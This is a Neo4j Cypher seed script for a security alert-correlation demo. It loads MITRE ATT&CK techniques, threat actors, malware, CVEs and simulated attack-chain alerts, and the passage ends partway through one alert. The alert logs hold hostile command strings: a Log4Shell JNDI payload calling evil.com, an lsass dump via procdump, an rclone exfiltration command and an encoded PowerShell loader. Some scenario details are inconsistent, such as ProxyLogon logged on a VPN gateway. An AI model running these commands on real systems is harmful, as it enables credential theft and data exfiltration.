// ============================================
// Neo4j Schema for SentraAI Alert Correlation - SHOWCASE VERSION
// Core MITRE ATT&CK + Realistic Attack Scenarios
// Auto-run on container startup via APOC
// ============================================

// Constraints (unique identifiers)
CREATE CONSTRAINT alert_id_unique IF NOT EXISTS FOR (a:Alert) REQUIRE a.id IS UNIQUE;
CREATE CONSTRAINT ioc_value_unique IF NOT EXISTS FOR (i:IOC) REQUIRE i.value IS UNIQUE;
CREATE CONSTRAINT mitre_id_unique IF NOT EXISTS FOR (m:MITRE) REQUIRE m.id IS UNIQUE;
CREATE CONSTRAINT actor_id_unique IF NOT EXISTS FOR (ta:ThreatActor) REQUIRE ta.id IS UNIQUE;
CREATE CONSTRAINT malware_id_unique IF NOT EXISTS FOR (mw:Malware) REQUIRE mw.id IS UNIQUE;
CREATE CONSTRAINT tool_id_unique IF NOT EXISTS FOR (t:Tool) REQUIRE t.id IS UNIQUE;
CREATE CONSTRAINT cve_id_unique IF NOT EXISTS FOR (c:CVE) REQUIRE c.id IS UNIQUE;
CREATE CONSTRAINT agent_id_unique IF NOT EXISTS FOR (ag:Agent) REQUIRE ag.id IS UNIQUE;

// Indexes for query performance
CREATE INDEX alert_timestamp IF NOT EXISTS FOR (a:Alert) ON (a.timestamp);
CREATE INDEX alert_rule_id IF NOT EXISTS FOR (a:Alert) ON (a.rule_id);
CREATE INDEX alert_level IF NOT EXISTS FOR (a:Alert) ON (a.level);
CREATE INDEX ioc_type IF NOT EXISTS FOR (i:IOC) ON (i.type);
CREATE INDEX ioc_reputation IF NOT EXISTS FOR (i:IOC) ON (i.reputation);

// ============================================
// MITRE ATT&CK TACTICS (Core 14)
// ============================================
MERGE (tac1:Tactic {id: 'TA0001', name: 'Initial Access', description: 'Techniques to gain initial foothold'})
MERGE (tac2:Tactic {id: 'TA0002', name: 'Execution', description: 'Techniques to run malicious code'})
MERGE (tac3:Tactic {id: 'TA0003', name: 'Persistence', description: 'Techniques to maintain access'})
MERGE (tac4:Tactic {id: 'TA0004', name: 'Privilege Escalation', description: 'Techniques to gain higher permissions'})
MERGE (tac5:Tactic {id: 'TA0005', name: 'Defense Evasion', description: 'Techniques to avoid detection'})
MERGE (tac6:Tactic {id: 'TA0006', name: 'Credential Access', description: 'Techniques to steal credentials'})
MERGE (tac7:Tactic {id: 'TA0007', name: 'Discovery', description: 'Techniques to gather information'})
MERGE (tac8:Tactic {id: 'TA0008', name: 'Lateral Movement', description: 'Techniques to move through network'})
MERGE (tac9:Tactic {id: 'TA0009', name: 'Collection', description: 'Techniques to gather data'})
MERGE (tac10:Tactic {id: 'TA0010', name: 'Exfiltration', description: 'Techniques to steal data'})
MERGE (tac11:Tactic {id: 'TA0011', name: 'Command and Control', description: 'Techniques to communicate with controlled systems'})
MERGE (tac12:Tactic {id: 'TA0040', name: 'Impact', description: 'Techniques to manipulate/destroy systems'})
MERGE (tac13:Tactic {id: 'TA0042', name: 'Resource Development', description: 'Techniques to establish resources'})
MERGE (tac14:Tactic {id: 'TA0043', name: 'Reconnaissance', description: 'Techniques to gather target information'});

// ============================================
// CORE MITRE ATT&CK TECHNIQUES (25 Key Techniques for Showcase)
// ============================================

// Initial Access
MERGE (m1:MITRE {id: 'T1190', name: 'Exploit Public-Facing Application', tactic: 'Initial Access', description: 'Exploiting web apps, VPNs, etc.'})
MERGE (m2:MITRE {id: 'T1566', name: 'Phishing', tactic: 'Initial Access', description: 'Spearphishing attachments/links'})
MERGE (m3:MITRE {id: 'T1078', name: 'Valid Accounts', tactic: 'Initial Access', description: 'Using stolen credentials'})
MERGE (m4:MITRE {id: 'T1133', name: 'External Remote Services', tactic: 'Initial Access', description: 'VPN, RDP, SSH exposure'})

// Execution
MERGE (m5:MITRE {id: 'T1059', name: 'Command and Scripting Interpreter', tactic: 'Execution', description: 'PowerShell, Bash, Python, etc.'})
MERGE (m6:MITRE {id: 'T1204', name: 'User Execution', tactic: 'Execution', description: 'Malicious file/user interaction'})

// Persistence
MERGE (m7:MITRE {id: 'T1505', name: 'Server Software Component', tactic: 'Persistence', description: 'Web shells, modules, extensions'})
MERGE (m8:MITRE {id: 'T1098', name: 'Account Manipulation', tactic: 'Persistence', description: 'Adding accounts, modifying permissions'})

// Privilege Escalation
MERGE (m9:MITRE {id: 'T1068', name: 'Exploitation for Privilege Escalation', tactic: 'Privilege Escalation', description: 'Kernel exploits, vulns'})
MERGE (m10:MITRE {id: 'T1548', name: 'Abuse Elevation Control Mechanism', tactic: 'Privilege Escalation', description: 'UAC bypass, sudo abuse'})

// Defense Evasion
MERGE (m11:MITRE {id: 'T1070', name: 'Indicator Removal', tactic: 'Defense Evasion', description: 'Clearing logs, timestamps'})
MERGE (m12:MITRE {id: 'T1027', name: 'Obfuscated Files or Information', tactic: 'Defense Evasion', description: 'Encoding, packing, encryption'})

// Credential Access
MERGE (m13:MITRE {id: 'T1110', name: 'Brute Force', tactic: 'Credential Access', description: 'Password spraying, credential stuffing'})
MERGE (m14:MITRE {id: 'T1003', name: 'OS Credential Dumping', tactic: 'Credential Access', description: 'LSASS, SAM, keychain'})

// Discovery
MERGE (m15:MITRE {id: 'T1082', name: 'System Information Discovery', tactic: 'Discovery', description: 'OS, hardware, network config'})
MERGE (m16:MITRE {id: 'T1018', name: 'Remote System Discovery', tactic: 'Discovery', description: 'Network scanning, AD enumeration'})
MERGE (m17:MITRE {id: 'T1069', name: 'Permission Groups Discovery', tactic: 'Discovery', description: 'Group membership enumeration'})

// Lateral Movement
MERGE (m18:MITRE {id: 'T1021', name: 'Remote Services', tactic: 'Lateral Movement', description: 'SMB, RDP, SSH, WinRM'})
MERGE (m19:MITRE {id: 'T1550', name: 'Use Alternate Authentication Material', tactic: 'Lateral Movement', description: 'Pass-the-hash, pass-the-ticket'})

// Collection
MERGE (m20:MITRE {id: 'T1005', name: 'Data from Local System', tactic: 'Collection', description: 'File discovery, staging'})
MERGE (m21:MITRE {id: 'T1039', name: 'Data from Network Shared Drive', tactic: 'Collection', description: 'SMB shares, NAS'})

// Command and Control
MERGE (m22:MITRE {id: 'T1071', name: 'Application Layer Protocol', tactic: 'Command and Control', description: 'HTTP, DNS, WebSocket'})
MERGE (m23:MITRE {id: 'T1573', name: 'Encrypted Channel', tactic: 'Command and Control', description: 'TLS, custom crypto'})

// Exfiltration
MERGE (m24:MITRE {id: 'T1041', name: 'Exfiltration Over C2 Channel', tactic: 'Exfiltration', description: 'Data over existing C2'})

// Impact
MERGE (m25:MITRE {id: 'T1486', name: 'Data Encrypted for Impact', tactic: 'Impact', description: 'Ransomware encryption'})

// Link techniques to tactics
MATCH (t:MITRE), (tac:Tactic) WHERE t.tactic = tac.name MERGE (t)-[:BELONGS_TO]->(tac);

// ============================================
// THREAT ACTORS (5 Notable Groups for Showcase)
// ============================================
MERGE (ta1:ThreatActor {id: 'APT29', name: 'APT29 (Cozy Bear)', aliases: ['Cozy Bear', 'The Dukes', 'NOBELIUM'], origin: 'Russia', motivation: 'Espionage', first_seen: '2008', description: 'Russian SVR-linked group, SolarWinds supply chain attack'})
MERGE (ta2:ThreatActor {id: 'APT28', name: 'APT28 (Fancy Bear)', aliases: ['Fancy Bear', 'Strontium', 'SOFACY'], origin: 'Russia', motivation: 'Espionage', first_seen: '2004', description: 'Russian GRU-linked group, DNC hack, NotPetya'})
MERGE (ta3:ThreatActor {id: 'Lazarus', name: 'Lazarus Group', aliases: ['Hidden Cobra', 'APT38'], origin: 'North Korea', motivation: 'Financial/Cybercrime', first_seen: '2009', description: 'WannaCry, Sony Pictures, crypto theft'})
MERGE (ta4:ThreatActor {id: 'FIN7', name: 'FIN7 (Carbanak)', aliases: ['Carbanak', 'Anunak'], origin: 'Unknown', motivation: 'Financial', first_seen: '2013', description: 'POS malware, financial theft, ransomware affiliate'})
MERGE (ta5:ThreatActor {id: 'LockBit', name: 'LockBit Ransomware', aliases: ['LockBit 3.0', 'LockBit Black'], origin: 'Unknown', motivation: 'Financial/Ransomware', first_seen: '2019', description: 'RaaS operator, double extortion, fast encryption'})

// ============================================
// MALWARE FAMILIES (10 Key Families)
// ============================================
MERGE (mw1:Malware {id: 'CobaltStrike', name: 'Cobalt Strike', type: 'C2 Framework', description: 'Legitimate red team tool, widely abused'})
MERGE (mw2:Malware {id: 'Mimikatz', name: 'Mimikatz', type: 'Credential Dumper', description: 'Windows credential extraction'})
MERGE (mw3:Malware {id: 'Metasploit', name: 'Metasploit', type: 'Exploitation Framework', description: 'Penetration testing framework'})
MERGE (mw4:Malware {id: 'Emotet', name: 'Emotet', type: 'Trojan/Loader', description: 'Modular banking trojan, loader for ransomware'})
MERGE (mw5:Malware {id: 'TrickBot', name: 'TrickBot', type: 'Banking Trojan', description: 'Modular malware, ransomware precursor'})
MERGE (mw6:Malware {id: 'Conti', name: 'Conti', type: 'Ransomware', description: 'Ransomware-as-a-Service, double extortion'})
MERGE (mw7:Malware {id: 'WannaCry', name: 'WannaCry', type: 'Ransomware/Worm', description: 'EternalBlue exploit, global impact 2017'})
MERGE (mw8:Malware {id: 'NotPetya', name: 'NotPetya', type: 'Wiper/Ransomware', description: 'Destructive wiper disguised as ransomware'})
MERGE (mw9:Malware {id: 'SolarWinds', name: 'SUNBURST/TEARDROP', type: 'Supply Chain/Backdoor', description: 'SolarWinds Orion supply chain compromise'})
MERGE (mw10:Malware {id: 'LockBit3', name: 'LockBit 3.0', type: 'Ransomware', description: 'Fast encryption, anti-analysis, RaaS'})

// ============================================
// TOOLS (Common Offensive Tools)
// ============================================
MERGE (tool1:Tool {id: 'BloodHound', name: 'BloodHound', category: 'AD Enumeration', description: 'Active Directory reconnaissance'})
MERGE (tool2:Tool {id: 'SharpHound', name: 'SharpHound', category: 'AD Enumeration', description: 'BloodHound data collector'})
MERGE (tool3:Tool {id: 'PsExec', name: 'PsExec', category: 'Lateral Movement', description: 'Microsoft Sysinternals remote execution'})
MERGE (tool4:Tool {id: 'WMI', name: 'WMI', category: 'Lateral Movement', description: 'Windows Management Instrumentation'})
MERGE (tool5:Tool {id: 'PowerShell', name: 'PowerShell', category: 'Execution', description: 'Windows automation framework'})
MERGE (tool6:Tool {id: 'Certutil', name: 'Certutil', category: 'Defense Evasion', description: 'Certificate utility, LOLBin'})
MERGE (tool7:Tool {id: 'BitsAdmin', name: 'BitsAdmin', category: 'Exfiltration', description: 'BITS transfer utility, LOLBin'})
MERGE (tool8:Tool {id: 'Rclone', name: 'Rclone', category: 'Exfiltration', description: 'Cloud storage sync, data theft'})

// ============================================
// KEY CVES (Exploited in the Wild)
// ============================================
MERGE (cve1:CVE {id: 'CVE-2021-44228', name: 'Log4Shell', severity: 'Critical', cvss: 10.0, description: 'Apache Log4j2 RCE', exploited: true, year: 2021})
MERGE (cve2:CVE {id: 'CVE-2021-34527', name: 'PrintNightmare', severity: 'Critical', cvss: 8.8, description: 'Windows Print Spooler RCE', exploited: true, year: 2021})
MERGE (cve3:CVE {id: 'CVE-2020-1472', name: 'Zerologon', severity: 'Critical', cvss: 10.0, description: 'Netlogon privilege escalation', exploited: true, year: 2020})
MERGE (cve4:CVE {id: 'CVE-2019-0708', name: 'BlueKeep', severity: 'Critical', cvss: 9.8, description: 'RDP RCE, wormable', exploited: true, year: 2019})
MERGE (cve5:CVE {id: 'CVE-2017-0144', name: 'EternalBlue', severity: 'Critical', cvss: 9.8, description: 'SMBv1 RCE, WannaCry/NotPetya', exploited: true, year: 2017})
MERGE (cve6:CVE {id: 'CVE-2023-23397', name: 'Outlook RCE', severity: 'Critical', cvss: 9.8, description: 'Microsoft Outlook zero-click RCE', exploited: true, year: 2023})
MERGE (cve7:CVE {id: 'CVE-2022-22965', name: 'Spring4Shell', severity: 'Critical', cvss: 9.8, description: 'Spring Framework RCE', exploited: true, year: 2022})
MERGE (cve8:CVE {id: 'CVE-2021-26855', name: 'ProxyLogon', severity: 'Critical', cvss: 9.8, description: 'Exchange Server SSRF', exploited: true, year: 2021})

// ============================================
// RELATIONSHIPS: Threat Actor -> Techniques
// ============================================
MATCH (ta:ThreatActor), (m:MITRE) WHERE ta.id = 'APT29' AND m.id IN ['T1190', 'T1566', 'T1078', 'T1059', 'T1505', 'T1070', 'T1003', 'T1082', 'T1021', 'T1071', 'T1041'] MERGE (ta)-[:USES_TECHNIQUE]->(m);
MATCH (ta:ThreatActor), (m:MITRE) WHERE ta.id = 'APT28' AND m.id IN ['T1190', 'T1566', 'T1059', 'T1204', 'T1098', 'T1068', 'T1027', 'T1003', 'T1018', 'T1021', 'T1071'] MERGE (ta)-[:USES_TECHNIQUE]->(m);
MATCH (ta:ThreatActor), (m:MITRE) WHERE ta.id = 'Lazarus' AND m.id IN ['T1190', 'T1566', 'T1204', 'T1059', 'T1505', 'T1070', 'T1003', 'T1082', 'T1021', 'T1071', 'T1486'] MERGE (ta)-[:USES_TECHNIQUE]->(m);
MATCH (ta:ThreatActor), (m:MITRE) WHERE ta.id = 'FIN7' AND m.id IN ['T1566', 'T1204', 'T1059', 'T1505', 'T1098', 'T1027', 'T1003', 'T1082', 'T1021', 'T1005', 'T1041', 'T1486'] MERGE (ta)-[:USES_TECHNIQUE]->(m);
MATCH (ta:ThreatActor), (m:MITRE) WHERE ta.id = 'LockBit' AND m.id IN ['T1190', 'T1078', 'T1059', 'T1505', 'T1027', 'T1003', 'T1018', 'T1021', 'T1550', 'T1005', 'T1041', 'T1486'] MERGE (ta)-[:USES_TECHNIQUE]->(m);

// ============================================
// RELATIONSHIPS: Threat Actor -> Malware
// ============================================
MATCH (ta:ThreatActor), (mw:Malware) WHERE ta.id = 'APT29' AND mw.id IN ['CobaltStrike', 'SolarWinds'] MERGE (ta)-[:USES_MALWARE]->(mw);
MATCH (ta:ThreatActor), (mw:Malware) WHERE ta.id = 'APT28' AND mw.id IN ['CobaltStrike', 'Metasploit'] MERGE (ta)-[:USES_MALWARE]->(mw);
MATCH (ta:ThreatActor), (mw:Malware) WHERE ta.id = 'Lazarus' AND mw.id IN ['WannaCry', 'TrickBot', 'CobaltStrike'] MERGE (ta)-[:USES_MALWARE]->(mw);
MATCH (ta:ThreatActor), (mw:Malware) WHERE ta.id = 'FIN7' AND mw.id IN ['Emotet', 'TrickBot', 'CobaltStrike', 'Conti'] MERGE (ta)-[:USES_MALWARE]->(mw);
MATCH (ta:ThreatActor), (mw:Malware) WHERE ta.id = 'LockBit' AND mw.id IN ['LockBit3', 'CobaltStrike', 'Mimikatz', 'Rclone'] MERGE (ta)-[:USES_MALWARE]->(mw);

// ============================================
// RELATIONSHIPS: Malware -> Techniques
// ============================================
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'CobaltStrike' AND m.id IN ['T1059', 'T1071', 'T1573', 'T1021', 'T1003'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'Mimikatz' AND m.id IN ['T1003', 'T1550'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'Metasploit' AND m.id IN ['T1059', 'T1190', 'T1068', 'T1021'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'Emotet' AND m.id IN ['T1566', 'T1204', 'T1059', 'T1071'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'TrickBot' AND m.id IN ['T1059', 'T1003', 'T1021', 'T1071', 'T1486'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'Conti' AND m.id IN ['T1059', 'T1003', 'T1021', 'T1071', 'T1486'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'WannaCry' AND m.id IN ['T1190', 'T1059', 'T1021', 'T1486'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'NotPetya' AND m.id IN ['T1190', 'T1059', 'T1021', 'T1486'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'SolarWinds' AND m.id IN ['T1190', 'T1505', 'T1071', 'T1573', 'T1005', 'T1041'] MERGE (mw)-[:USES_TECHNIQUE]->(m);
MATCH (mw:Malware), (m:MITRE) WHERE mw.id = 'LockBit3' AND m.id IN ['T1059', 'T1003', 'T1021', 'T1071', 'T1486'] MERGE (mw)-[:USES_TECHNIQUE]->(m);

// ============================================
// RELATIONSHIPS: CVE -> Techniques (Exploitation)
// ============================================
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2021-44228' AND m.id = 'T1190' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2021-34527' AND m.id IN ['T1068', 'T1190'] MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2020-1472' AND m.id = 'T1068' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2019-0708' AND m.id = 'T1190' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2017-0144' AND m.id IN ['T1190', 'T1021'] MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2023-23397' AND m.id = 'T1190' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2022-22965' AND m.id = 'T1190' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);
MATCH (c:CVE), (m:MITRE) WHERE c.id = 'CVE-2021-26855' AND m.id = 'T1190' MERGE (c)-[:EXPLOITS_TECHNIQUE]->(m);

// ============================================
// RELATIONSHIPS: Tool -> Techniques
// ============================================
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'BloodHound' AND m.id IN ['T1018', 'T1069', 'T1082'] MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'PsExec' AND m.id = 'T1021' MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'WMI' AND m.id = 'T1021' MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'PowerShell' AND m.id IN ['T1059', 'T1082', 'T1018'] MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'Certutil' AND m.id = 'T1027' MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'BitsAdmin' AND m.id = 'T1041' MERGE (t)-[:ENABLES_TECHNIQUE]->(m);
MATCH (t:Tool), (m:MITRE) WHERE t.id = 'Rclone' AND m.id = 'T1041' MERGE (t)-[:ENABLES_TECHNIQUE]->(m);

// ============================================
// SAMPLE AGENTS (Simulated endpoints)
// ============================================
MERGE (ag1:Agent {id: '001', name: 'web-server-01', ip: '10.0.1.50', os: 'Linux', role: 'Web Server', location: 'DMZ'})
MERGE (ag2:Agent {id: '002', name: 'db-server-01', ip: '10.0.1.51', os: 'Linux', role: 'Database', location: 'Internal'})
MERGE (ag3:Agent {id: '003', name: 'dc-01', ip: '10.0.1.10', os: 'Windows', role: 'Domain Controller', location: 'Internal'})
MERGE (ag4:Agent {id: '004', name: 'workstation-01', ip: '10.0.2.100', os: 'Windows', role: 'Workstation', location: 'Internal'})
MERGE (ag5:Agent {id: '005', name: 'vpn-gateway', ip: '10.0.1.5', os: 'Linux', role: 'VPN Gateway', location: 'DMZ'})

// ============================================
// SHOWCASE ATTACK SCENARIOS (5 Realistic Attack Chains)
// ============================================

// SCENARIO 1: APT29-style Supply Chain / Web App Exploit -> Credential Access -> Lateral Movement
// Alert 1: Initial exploit of public-facing app (Log4Shell)
MERGE (a1:Alert {
    id: 'alert-001',
    timestamp: datetime('2024-01-15T08:30:00Z'),
    rule_id: '100001',
    level: 15,
    description: 'Log4Shell exploitation attempt detected',
    groups: ['exploit', 'web', 'rce'],
    full_log: 'WAF blocked Log4Shell payload in HTTP header: ${jndi:ldap://evil.com/x}',
    location: '/var/log/nginx/access.log',
    source_ip: '203.0.113.45',
    target_host: 'web-server-01'
})
MERGE (a1)-[:FROM_AGENT]->(ag1)
MERGE (a1)-[:USES_TECHNIQUE]->(m1)
MERGE (a1)-[:EXPLOITS_CVE]->(cve1)
MERGE (ioc1:IOC {value: '203.0.113.45', type: 'ip', reputation: 'malicious', first_seen: '2024-01-15', tags: ['apt29', 'log4shell']})
MERGE (a1)-[:HAS_IOC]->(ioc1)
MERGE (ioc2:IOC {value: 'evil.com', type: 'domain', reputation: 'malicious', first_seen: '2024-01-15', tags: ['c2', 'apt29']})
MERGE (a1)-[:HAS_IOC]->(ioc2)

// Alert 2: Web shell deployed (Persistence)
MERGE (a2:Alert {
    id: 'alert-002',
    timestamp: datetime('2024-01-15T08:35:00Z'),
    rule_id: '100002',
    level: 12,
    description: 'Suspicious JSP file uploaded - potential web shell',
    groups: ['persistence', 'web', 'shell'],
    full_log: 'File upload: /var/www/html/uploads/shell.jsp (5.2KB)',
    location: '/var/log/apache/access.log',
    source_ip: '203.0.113.45',
    target_host: 'web-server-01'
})
MERGE (a2)-[:FROM_AGENT]->(ag1)
MERGE (a2)-[:USES_TECHNIQUE]->(m7)
MERGE (a2)-[:HAS_IOC]->(ioc1)

// Alert 3: Credential dumping from web server
MERGE (a3:Alert {
    id: 'alert-003',
    timestamp: datetime('2024-01-15T09:15:00Z'),
    rule_id: '100003',
    level: 14,
    description: 'LSASS memory dump detected via procdump',
    groups: ['credential_access', 'dump'],
    full_log: 'procdump.exe -ma lsass.exe C:\\Temp\\lsass.dmp',
    location: '/var/log/sysmon.log',
    source_ip: '203.0.113.45',
    target_host: 'web-server-01'
})
MERGE (a3)-[:FROM_AGENT]->(ag1)
MERGE (a3)-[:USES_TECHNIQUE]->(m14)
MERGE (a3)-[:USES_MALWARE]->(mw2)
MERGE (a3)-[:HAS_IOC]->(ioc1)
MERGE (ioc3:IOC {value: 'a1b2c3d4e5f6...', type: 'hash', reputation: 'malicious', tags: ['mimikatz', 'procdump']})
MERGE (a3)-[:HAS_IOC]->(ioc3)

// Alert 4: Lateral movement to Domain Controller via Pass-the-Hash
MERGE (a4:Alert {
    id: 'alert-004',
    timestamp: datetime('2024-01-15T10:00:00Z'),
    rule_id: '100004',
    level: 15,
    description: 'Pass-the-Hash authentication to Domain Controller',
    groups: ['lateral_movement', 'pth', 'dc'],
    full_log: 'SMB session from web-server-01 to dc-01 using NTLM hash',
    location: '/var/log/samba.log',
    source_ip: '10.0.1.50',
    target_host: 'dc-01'
})
MERGE (a4)-[:FROM_AGENT]->(ag3)
MERGE (a4)-[:USES_TECHNIQUE]->(m19)
MERGE (a4)-[:HAS_IOC]->(ioc4:IOC {value: '10.0.1.50', type: 'ip', reputation: 'suspicious', tags: ['lateral', 'compromised']})
MERGE (ioc5:IOC {value: 'admin@corp.local', type: 'account', reputation: 'compromised', tags: ['pth', 'domain_admin']})
MERGE (a4)-[:HAS_IOC]->(ioc5)

// Alert 5: Domain enumeration via BloodHound
MERGE (a5:Alert {
    id: 'alert-005',
    timestamp: datetime('2024-01-15T10:15:00Z'),
    rule_id: '100005',
    level: 10,
    description: 'SharpHound execution detected - AD enumeration',
    groups: ['discovery', 'ad', 'enumeration'],
    full_log: 'SharpHound.exe -c All -d corp.local --zipfilename bloodhound.zip',
    location: 'C:\\Windows\\Sysmon\\Operational.evtx',
    source_ip: '10.0.1.10',
    target_host: 'dc-01'
})
MERGE (a5)-[:FROM_AGENT]->(ag3)
MERGE (a5)-[:USES_TECHNIQUE]->(m16)
MERGE (a5)-[:USES_TECHNIQUE]->(m17)
MERGE (a5)-[:USES_TOOL]->(tool2)
MERGE (a5)-[:HAS_IOC]->(ioc6:IOC {value: 'bloodhound.zip', type: 'file', reputation: 'suspicious', tags: ['ad', 'enumeration']})

// Alert 6: Data staging and exfiltration
MERGE (a6:Alert {
    id: 'alert-006',
    timestamp: datetime('2024-01-15T11:30:00Z'),
    rule_id: '100006',
    level: 13,
    description: 'Large data transfer to external IP via Rclone',
    groups: ['exfiltration', 'collection', 'cloud'],
    full_log: 'rclone copy /staged_data remote:exfil --progress --bwlimit 10M',
    location: '/var/log/audit.log',
    source_ip: '10.0.1.10',
    target_host: 'dc-01'
})
MERGE (a6)-[:FROM_AGENT]->(ag3)
MERGE (a6)-[:USES_TECHNIQUE]->(m21)
MERGE (a6)-[:USES_TECHNIQUE]->(m24)
MERGE (a6)-[:USES_TOOL]->(tool8)
MERGE (a6)-[:HAS_IOC]->(ioc7:IOC {value: '198.51.100.100', type: 'ip', reputation: 'malicious', tags: ['c2', 'exfil', 'apt29']})
MERGE (a6)-[:HAS_IOC]->(ioc8:IOC {value: 'exfil.apt29-infra.net', type: 'domain', reputation: 'malicious', tags: ['c2', 'exfil']})

// SCENARIO 2: FIN7-style Phishing -> Emotet -> TrickBot -> Conti Ransomware
MERGE (a7:Alert {
    id: 'alert-007',
    timestamp: datetime('2024-02-20T09:00:00Z'),
    rule_id: '200001',
    level: 12,
    description: 'Phishing email with malicious Excel attachment',
    groups: ['phishing', 'initial_access', 'email'],
    full_log: 'User opened Invoice_Q1_2024.xlsm - macro execution detected',
    location: '/var/log/email-gateway.log',
    source_ip: '198.51.100.50',
    target_host: 'workstation-01'
})
MERGE (a7)-[:FROM_AGENT]->(ag4)
MERGE (a7)-[:USES_TECHNIQUE]->(m2)
MERGE (a7)-[:HAS_IOC]->(ioc9:IOC {value: '198.51.100.50', type: 'ip', reputation: 'malicious', tags: ['phishing', 'fin7']})
MERGE (ioc10:IOC {value: 'Invoice_Q1_2024.xlsm', type: 'file', reputation: 'malicious', tags: ['macro', 'emotet']})
MERGE (a7)-[:HAS_IOC]->(ioc10)

MERGE (a8:Alert {
    id: 'alert-008',
    timestamp: datetime('2024-02-20T09:05:00Z'),
    rule_id: '200002',
    level: 13,
    description: 'Emotet loader execution - PowerShell download',
    groups: ['execution', 'loader', 'emotet'],
    full_log: 'powershell.exe -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0...',
    location: 'C:\\Windows\\Sysmon\\Operational.evtx',
    source_ip: '198.51.100.50',
    target_host: 'workstation-01'
})
MERGE (a8)-[:FROM_AGENT]->(ag4)
MERGE (a8)-[:USES_TECHNIQUE]->(m5)
MERGE (a8)-[:USES_MALWARE]->(mw4)
MERGE (a8)-[:HAS_IOC]->(ioc11:IOC {value: 'malware-delivery.fin7-infra.com', type: 'domain', reputation: 'malicious', tags: ['emotet', 'c2']})
MERGE (a8)-[:HAS_IOC]->(ioc10)

MERGE (a9:Alert {
    id: 'alert-009',
    timestamp: datetime('2024-02-20T09:30:00Z'),
    rule_id: '200003',
    level: 14,
    description: 'TrickBot module injection - credential theft',
    groups: ['credential_access', 'banking', 'trickbot'],
    full_log: 'TrickBot webinject DLL loaded into chrome.exe, firefox.exe',
    location: 'C:\\Windows\\Sysmon\\Operational.evtx',
    source_ip: '198.51.100.50',
    target_host: 'workstation-01'
})
MERGE (a9)-[:FROM_AGENT]->(ag4)
MERGE (a9)-[:USES_TECHNIQUE]->(m13)
MERGE (a9)-[:USES_TECHNIQUE]->(m14)
MERGE (a9)-[:USES_MALWARE]->(mw5)
MERGE (a9)-[:HAS_IOC]->(ioc12:IOC {value: 'trickbot-c2.fin7.net', type: 'domain', reputation: 'malicious', tags: ['trickbot', 'c2']})

MERGE (a10:Alert {
    id: 'alert-010',
    timestamp: datetime('2024-02-20T14:00:00Z'),
    rule_id: '200004',
    level: 15,
    description: 'Conti ransomware encryption initiated',
    groups: ['ransomware', 'impact', 'encryption'],
    full_log: 'FILE ENCRYPTED: *.contia extension - README_CONTI.txt dropped in all directories',
    location: 'C:\\Windows\\Security\\Operational.evtx',
    source_ip: '198.51.100.50',
    target_host: 'workstation-01'
})
MERGE (a10)-[:FROM_AGENT]->(ag4)
MERGE (a10)-[:USES_TECHNIQUE]->(m25)
MERGE (a10)-[:USES_MALWARE]->(mw6)
MERGE (a10)-[:HAS_IOC]->(ioc13:IOC {value: 'README_CONTI.txt', type: 'file', reputation: 'malicious', tags: ['ransom_note', 'conti']})
MERGE (a10)-[:HAS_IOC]->(ioc14:IOC {value: 'conti-leak-site.onion', type: 'domain', reputation: 'malicious', tags: ['leak_site', 'double_extortion']})

// SCENARIO 3: LockBit RaaS Affiliate - VPN Exploit -> Lateral -> Ransomware
MERGE (a11:Alert {
    id: 'alert-011',
    timestamp: datetime('2024-03-10T02:00:00Z'),
    rule_id: '300001',
    level: 15,
    description: 'VPN vulnerability exploitation (CVE-2021-26855 ProxyLogon)',
    groups: ['exploit', 'vpn', 'initial_access'],
    full_log: 'Exchange Server SSRF exploit from external IP - ProxyLogon chain',
    location: '/var/log/vpn.log',
    source_ip: '203.0.113.200',
    target_host: 'vpn-gateway'
})
MERGE (a11)-[:FROM_AGENT]->(ag5)
MERGE (a11)-[:USES_TECHNIQUE]->(m1)
MERGE (a11)-[:EXPLOITS_CVE]->(cve8)
MERGE (a11)-[:HAS_IOC]->(ioc15:IOC {value: '203.0.113.200', type: 'ip', reputation: 'malicious', tags: ['lockbit', 'proxylogon', 'initial_access']})

MERGE (a12:Alert {
    id: 'alert-012',
    timestamp: datetime('2024-03-10T02:15:00Z'),
    rule_id: '300002',
    level: 12,
